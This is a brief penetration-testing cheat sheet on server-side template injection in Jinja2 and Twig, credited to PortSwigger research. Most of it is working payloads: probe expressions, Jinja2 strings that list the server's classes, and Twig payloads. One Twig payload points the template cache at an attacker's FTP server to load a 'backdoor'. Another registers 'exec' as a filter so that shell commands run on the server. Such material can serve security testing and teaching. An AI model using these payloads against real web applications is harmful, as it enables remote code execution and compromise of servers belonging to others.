# Jinja 2 Template Injection

Characteristic payload
```
{{'7' * 7}}
```
Renders as:

```
7777777
```

### Extract classes from the server.

```
{{ [].class.base.subclasses() }} # get all classes
{{''.class.mro()[1].subclasses()}}
```
-------------------------------------------------------------------

# Twig Template Injection

Characteristic payload
```
{{'7' * 7}}
```
Renders as:

```
49
```

### Load a backdoor into non sandboxed Twig

```
{{_self.env.setCache("ftp://<your-FTP-server>:2121")}}
{{_self.env.loadTemplate("backdoor")}}
```
To execute commands just register an exec and then invoke it

```
public function getFilter($name)
{
        [snip]
        foreach ($this->filterCallbacks as $callback) {
        if (false !== $filter = call_user_func($callback, $name)) {
            return $filter;
        }
    }
    return false;
}

public function registerUndefinedFilterCallback($callable)
{
    $this->filterCallbacks[] = $callable;
} 


{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}
```

> This page was compiled by the help of James Kettle's research at https://portswigger.net/blog/server-side-template-injection